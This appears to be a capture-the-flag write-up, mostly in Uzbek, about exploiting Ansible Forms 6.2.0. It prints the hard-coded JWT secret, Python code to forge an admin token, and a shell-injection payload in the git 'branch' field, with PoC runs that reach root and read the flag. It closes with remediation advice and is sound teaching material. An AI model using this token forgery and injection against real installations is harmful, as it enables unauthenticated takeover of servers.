# Internal Ops Panel

| Maydon | Qiymat |
|---|---|
| **Category** | Web |
| **Points** | 250 |
| **Author** | `devjr` |
| **Flag** | `BYPASS{58130d67d982fefba89c091e26530536}` |
| Task nomi | Internal Ops Panel |
| Ball | 250 |
| Muallif | devjr |
| Target | `http://52.64.166.37:20144/` |
| Sana | 2026-12-27 |
| Ilova | Ansible Forms **6.2.0** |
| Natija | Autentifikatsiyasiz (unauthenticated) Remote Code Execution — **root** huquqida |
| Flag | `BYPASS{58130d67d982fefba89c091e26530536}` |

> Task matni: *"A small internal tool some ops teams use to trigger automated jobs from a web form, instead of SSHing in by hand. Find out what it trusts that it really shouldn't."*
>
> Tarjima: *"Ops jamoalari SSH orqali qo'lda kirish o'rniga, veb-formadan avtomatlashtirilgan joblarni ishga tushirish uchun ishlatadigan kichik ichki vosita. Nima uchun ishonishi kerak bo'lmagan narsaga ishonishini aniqlang."*

---

## 1. Xulosa (TL;DR)

Server — **Ansible Forms 6.2.0** edi. Ikki zaiflik bir-biriga ulanib, hech qanday parolsiz, hech qanday hisob ochmasdan to'liq server egallashiga olib keldi:

1. **CVE-2026-73969 (Critical, 9.8, CWE-798 — Hard-coded credentials)** — JWT imzolash siri (`ACCESS_TOKEN_SECRET`) o'rnatilmaganda, manba koddagi **qattiq kodlangan (hard-coded) standart secret** ishlatiladi. Token bazada qayta tekshirilmaydi, shuning uchun ochiq manba kodidan olingan secret bilan admin huquqli JWT ni soxtalashtirish (forge) mumkin.
2. **CVE-2026-73968 (High, 7.2, CWE-78 — OS Command Injection)** — Repository yaratishda `branch` maydoni `spawn(..., {shell: true})` orqali ishga tushiriladigan shell buyrug'iga to'g'ridan-to'g'ri interpolyatsiya qilinadi. Shell metabelgilar (`;`, `#`) orqali ixtiyoriy buyruq bajariladi.

Zanjir: **soxtalashtirilgan admin JWT → repository yaratish (`branch` da injection) → fon (background) `git clone` jarayonida buyruq ijro → natija bazada saqlanadi → API orqali o'qib olish → `/root/flag.txt`.**

---

## 2. Reconnaissance (kashfiyot bosqichi)

### 2.1. Dastlabki javob

```bash
curl -s -i http://52.64.166.37:20144/
```

Javob:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=e30=; path=/; httponly
Set-Cookie: session.sig=zyKWSgx4-T-dOVGqf9A4m2bCdN4; path=/; httponly

<!DOCTYPE html>
<html lang="en">
  <title>Ansible Forms</title>
  <script type="module" crossorigin src="/assets/index-BkIsj0am.js"></script>
  ...
```

Ilova — Vue.js SPA (Single Page Application). `session` cookie har doim `e30=` (`{}` ning base64 ko'rinishi) va `session.sig` har doim bir xil qiymatga ega edi — bu keyinchalik e'tibor berilgan, ammo asosiy yo'l JWT bo'lib chiqdi.

### 2.2. Frontend JS dan API xaritasi

```bash
curl -s http://52.64.166.37:20144/assets/index-BkIsj0am.js -o app.js  # 3,059,177 bayt
grep -oE '"/[a-zA-Z0-9_/.-]*"' app.js | sort -u
```

Topilgan endpointlar (tanlanganlar):

```
/api/v2/auth/login            /api/v2/auth/logout
/api/v2/profile               /api/v2/token
/api/v2/version               /api/v2/app/config
/api/v2/auth/settings         /api/v2/schema
/api/v2/stored-jobs           /api/v2/settings
/api/v2/job/                  /api/v2/job/upload/
/api/v2/config                /api/v2/config/check
/api/v2/docs/                 (Swagger UI)
```

Login mexanizmi JS dan aniqlandi:

```js
"Basic " + btoa(`${username}:${password}`)
axios.post("/api/v2/auth/login", {}, { headers: { Authorization: ... } })
```

Ya'ni login — **HTTP Basic Auth** bilan `POST /api/v2/auth/login`, muvaffaqiyatda JWT (access + refresh token) qaytariladi.

### 2.3. Versiya va ochiq ma'lumotlar

```bash
curl -s http://52.64.166.37:20144/api/v2/version
# {"version":"6.2.0","server":{"gitSha":"unknown","dirty":false,"buildTime":"unknown"}}

curl -s http://52.64.166.37:20144/api/v2/app/config
# {"navHomeLabel":"Forms","navHomeIcon":"home"}

curl -s http://52.64.166.37:20144/api/v2/auth/settings
# {"azureAdEnabled":false,"azureGroupfilter":"","azureGraphUrl":"https://graph.microsoft.com",
#  "oidcEnabled":false,"oidcIssuer":"","oidcGroupfilter":""}
```

`/api/v2/schema` **autentifikatsiyasiz** ochiq bo'lib chiqdi — bazaning barcha jadvallarini sanab berdi (`users`, `credentials`, `jobs`, `job_output`, `repositories`, `settings`, `tokens`, ...). Bu zaiflikning o'zi emas, lekin server sozlamasi "default" holatda ekaniga ishonch berdi.

Himoyalangan endpointlar (`/api/v2/config`, `/api/v2/profile`, `/api/v2/stored-jobs`, ...) autentifikatsiyasiz `401 Unauthorized` qaytaradi — demak, bypass autentifikatsiya qatlamida qidirilishi kerak.

### 2.4. `admin` hisobining mavjudligi va user enumeration

```bash
curl -s -X POST http://52.64.166.37:20144/api/v2/auth/login -u admin:admin -d ''
# {"error":"Authentication failed","details":"Wrong password"}

curl -s -X POST http://52.64.166.37:20144/api/v2/auth/login -u nonexistent123:password -d ''
# {"error":"Authentication failed","details":"User nonexistent123 not found"}
```

Xatolik matni foydalanuvchi mavjudligini ochib beradi (user enumeration), lekin asosiy yo'l parolni topish emas — **tokenni soxtalashtirish** edi.

### 2.5. Swagger hujjati

`GET /api/v2/docs/` — Swagger UI ochiq. Undan barcha marshrutlar va xavfsizlik sxemasi olindi:

- `basicAuth` — login uchun;
- `bearerAuth` (JWT) — qolgan API uchun;
- Maxsus endpointlar: `POST /query` (SQL query bajarish), `POST /expression` (JavaScript expression baholash), `POST /repository` (git repository yaratish), `POST /job` (job ishga tushirish).

Bularning barchasi JWT talab qiladi — demak, avval JWT muammosini hal qilish kerak.

---

## 3. Zaiflik 1: Hard-coded JWT secret → autentifikatsiya bypass

### 3.1. Manba kod tahlili

Ochiq manba kod (`github.com/ansibleforms/ansibleforms`) tekshirildi. Zaiflik quyidagi fayllarda:

| Fayl | Muammo |
|---|---|
| `server/config/auth.config.js` | `ACCESS_TOKEN_SECRET` o'rnatilmagan bo'lsa, qattiq kodlangan fallback secret ishlatiladi: **`j6fz%Q9S2YJC?x\|u`** |
| `server/src/auth/auth_jwt.js` | JWT strategiyasi token payload'ini bazada qayta tekshirmaydi (DB lookup yo'q) |
| `server/src/lib/middleware.js` | `roles` va `options` to'g'ridan-to'g'ri token claimlaridan o'qiladi |

Yozgi (patched) versiyada bu secret olib tashlangan: hozirgi `main` da `ACCESS_TOKEN_SECRET` yo'qligi haqida ogohlantirish chiqadi va har jarayon uchun tasodifiy secret generatsiya qilinadi (test fayllarida eski secret `OLD_DEFAULT_SECRET` sifatida saqlangan). Target esa hali ham **6.2.0** — ya'ni yamoqdan oldingi versiya.

### 3.2. JWT soxtalashtirish

JWT uch qismdan iborat: `base64url(header).base64url(payload).base64url(HMAC-SHA256(secret))`. Secret ma'lum bo'lgani uchun istalgan payload imzolab bo'ladi. Admin payload:

```json
{
  "header":  { "alg": "HS256", "typ": "JWT" },
  "payload": {
    "user": {
      "username": "__af_vuln_probe__",
      "type": "local",
      "roles": ["admin"],
      "options": {
        "showSettings": true,
        "showDesigner": true,
        "showLogs": true,
        "allowBackupOps": true,
        "allowScheduledJobs": true,
        "allowStoredJobs": true
      }
    },
    "access": true,
    "iss": "ansibleforms",
    "iat": <hozirgi vaqt>,
    "exp": <hozirgi vaqt + 600>
  }
}
```

Imzolash — Python `hmac` + `hashlib.sha256` bilan, secret sifatida `j6fz%Q9S2YJC?x|u`:

```python
import base64, hashlib, hmac, json, time

def _b64url(raw: bytes) -> bytes:
    return base64.urlsafe_b64encode(raw).rstrip(b"=")

def forge_token(secret="j6fz%Q9S2YJC?x|u", issuer="ansibleforms"):
    header = {"alg": "HS256", "typ": "JWT"}
    now = int(time.time())
    payload = {
        "user": {
            "username": "__af_vuln_probe__",
            "type": "local",
            "roles": ["admin"],
            "options": {
                "showSettings": True, "showDesigner": True, "showLogs": True,
                "allowBackupOps": True, "allowScheduledJobs": True, "allowStoredJobs": True,
            },
        },
        "access": True, "iss": issuer, "iat": now, "exp": now + 600,
    }
    signing_input = (
        _b64url(json.dumps(header, separators=(",", ":")).encode())
        + b"." + _b64url(json.dumps(payload, separators=(",", ":")).encode())
    )
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return (signing_input + b"." + _b64url(sig)).decode()
```

### 3.3. Tasdiqlash

```bash
curl -s http://52.64.166.37:20144/api/v2/profile -H "Authorization: Bearer <SOXTALASHTIRILGAN_TOKEN>"
# HTTP 200 — token qabul qilindi (401 emas)
```

**Natija: hech qanday haqiqiy hisobga kirish, parol yoki sessiya talab qilinmay, to'liq admin huquqli token olindi.** Bu — "nima uchun ishonishi kerak bo'lmagan narsaga ishonishi" ning birinchi qismi: server tokenning imzosini tekshiradi, lekin imzo kaliti dunyoga ochiq.

---

## 4. Zaiflik 2: Git operatsiyalarida OS command injection → RCE

### 4.1. Manba kod tahlili

| Fayl | Muammo |
|---|---|
| `server/src/models/repo.model.js` | `uri`, `branch`, `name`, hostname qiymatlari tozalab (sanitize) qilinmasdan satrga interpolyatsiya qilinadi |
| `server/src/lib/cmd.js` | Buyruqlar `spawn(..., {shell: true})` bilan bajariladi — shell metabelgilari (`;`, `&&`, `\|`, `` ` ``, `$(...)`, `#`) faol |

Repository yaratilganda server fon rejimda quyidagidek buyruq ishga tushiradi (xulosa):

```bash
git clone -b <branch> <uri>
```

`branch` maydoni foydalanuvchi boshqaradigan bo'lgani uchun, unda `;` bilan buyruqni tugatib, o'z buyrug'ini qo'shib, `#` bilan qoldiqni sharhga aylantirish mumkin.

### 4.2. Injection payloadi

```json
POST /api/v2/repository
Authorization: Bearer <admin token>

{
  "name": "af_poc_<timestamp>",
  "uri": "https://example.invalid/poc.git",
  "branch": "main; sh -c 'echo ___AF_POC_START___; <BUYRUQ> 2>&1; echo ___AF_POC_END___' #",
  "description": "PoC test repository",
  "useForForms": false,
  "useForPlaybooks": false
}
```

Buyruq natijasi `git clone` ning stdout/stderr ichiga aralashadi va server uni bazadagi `output` maydoniga yozadi. Shuning uchun natijani `___AF_POC_START___` / `___AF_POC_END___` markerlari orasiga o'rab, keyinchalik `GET /api/v2/repository` (ro'yxat) endpointini poll qilish orqali aniq ajratib olish mumkin. Detail endpoint (`GET /repository/:name`) yaratish vaqtidagi yozuvni keshlab qoladi, shuning uchun **ro'yxat** endpointi ishlatiladi.

### 4.3. Tozalash

Har bir testdan keyin yaratilgan repository yozuvi `DELETE /api/v2/repository/<name>` bilan o'chirildi.

---

## 5. Exploit zanjiri (amaliy bajarilish)

Foydalanilgan tayyor PoC: `github.com/blaipr/ansibleforms-rce-poc` (`poc.py`, CVE-2026-73969 + CVE-2026-73968 zanjiri). U quyidagilarni avtomatlashtiradi: versiyani tekshirish → token soxtalashtirish → `/api/v2/profile` da tekshirish → injection → poll → markerlar orasidan natijani ajratish → tozalash.

### 5.1. Bosqich 1 — `id` bilan RCE tasdiqlash

```bash
python3 poc.py --url http://52.64.166.37:20144 --cmd 'id; hostname; pwd; whoami'
```

Natija:

```text
[*] Connecting to http://52.64.166.37:20144 ...
[+] AnsibleForms 6.2.0 detected
[*] Forged admin JWT with default secret
[+] Token accepted
[*] Injecting: id; hostname; pwd; whoami
[+] Output:

uid=0(root) gid=0(root) groups=0(root)
dc7a23ae170d
/tmp/repositories
root
```

Buyruqlar **root** huquqida, `/tmp/repositories` katalogida bajarildi.

### 5.2. Bosqich 2 — Flag faylini topish

```bash
python3 poc.py --url http://52.64.166.37:20144 \
  --cmd 'ls -la /; ls -la /flag* /app/flag* /home/* 2>/dev/null; find / -maxdepth 3 -iname "*flag*" 2>/dev/null | head -20'
```

Natijada:

```text
/root/flag.txt
```

### 5.3. Bosqich 3 — Flagni o'qish

```bash
python3 poc.py --url http://52.64.166.37:20144 --cmd 'cat /root/flag.txt; ls -la /app /root'
```

Natija:

```text
BYPASS{58130d67d982fefba89c091e26530536}
```

`/root/flag.txt` — `-r-------- 1 root root`, faqat root o'qiy oladigan fayl edi. Bu — RCE haqiqatan root ekanini mustaqil tasdiqlaydi.

---

## 6. Xavfsizlik tahlili va remediatsiya

### Nima noto'g'ri bo'lgan?

1. **Hard-coded secret (CWE-798)** — imzolash kaliti manba koddagi. Har kim kodni ko'rib, admin token yasay oladi. Server tokenni ishonchli deb qabul qiladi, chunki imzo "to'g'ri" — lekin kalit sir emas.
2. **Token claimlariga ishonch** — `roles`/`options` bazadan tekshirilmagan holda token ichidan olinadi; soxtalashtirilgan token har qanday huquqni o'zi berib qo'yadi.
3. **Shell injection (CWE-78)** — foydalanuvchi kiritig'i `shell: true` buyrug'iga sanitizatsiyasiz kiradi. `branch` maydoni "faqat branch nomi" deb qabul qilingan, ammo server uni shell sintaksisi sifatida talqin qiladi.
4. **Ochiq diagnostika endpointlari** — `/api/v2/schema` autentifikatsiyasiz bazaning tuzilishini ochib beradi (zaiflik emas, lekin reconni osonlashtiradi).
5. **User enumeration** — login xatoliklarida "User X not found" / "Wrong password" farqi.

### Remediatsiya

- Ansible Forms **6.2.1 yoki undan yuqori** versiyaga yangilash (ikala zaiflik ham tuzatilgan).
- `ACCESS_TOKEN_SECRET` ni kuchli, tasodifiy qiymatga (≥ 32 belgili) o'rnatish; 6.2.1+ da o'rnatilmagan bo'lsa, jarayon uchun tasodifiy secret generatsiya qilinadi.
- `ENCRYPTION_SECRET` ni ham default emas, kuchli qiymat bilan almashtirish.
- Boshqaruv interfeysini faqat ishonchli tarmoqqa ochish (VPN / reverse proxy + IP cheklov).
- Shellga satr interpolyatsiyasi o'rniga argumentlar massivi bilan `spawn` (shellsiz) ishlatish, yoki barcha foydalanuvchi kiritig'ini validatsiya qilish.

---

## 7. Xulosa

"Internal Ops Panel" da asosiy xato — **server o'zining ishonchli deb hisoblagan narsalariga (hard-coded JWT kalitiga va foydalanuvchi kiritgan `branch` satriga) haqiqatdan ham ishonchi borligi**. Birinchi zaiflik eshikni ochadi (admin token), ikkinchisi esa eshikdan ichkariga kirib, serverni butunlay egallaydi (root RCE). Ikki zaiflikning har biri alohida jiddiy, birgalikda esa autentifikatsiyasiz to'liq buzilish beradi. Flag: `BYPASS{58130d67d982fefba89c091e26530536}`.

### Manbalar

- GHSA-g27f-cjvv-42rf — CVE-2026-73969 (hard-coded JWT secret)
- GHSA-56pr-p4x6-mwm6 — CVE-2026-73968 (git command injection)
- `github.com/ansibleforms/ansibleforms` — manba kod
- `github.com/blaipr/ansibleforms-rce-poc` — PoC (Blai Peidro, @blaipr)
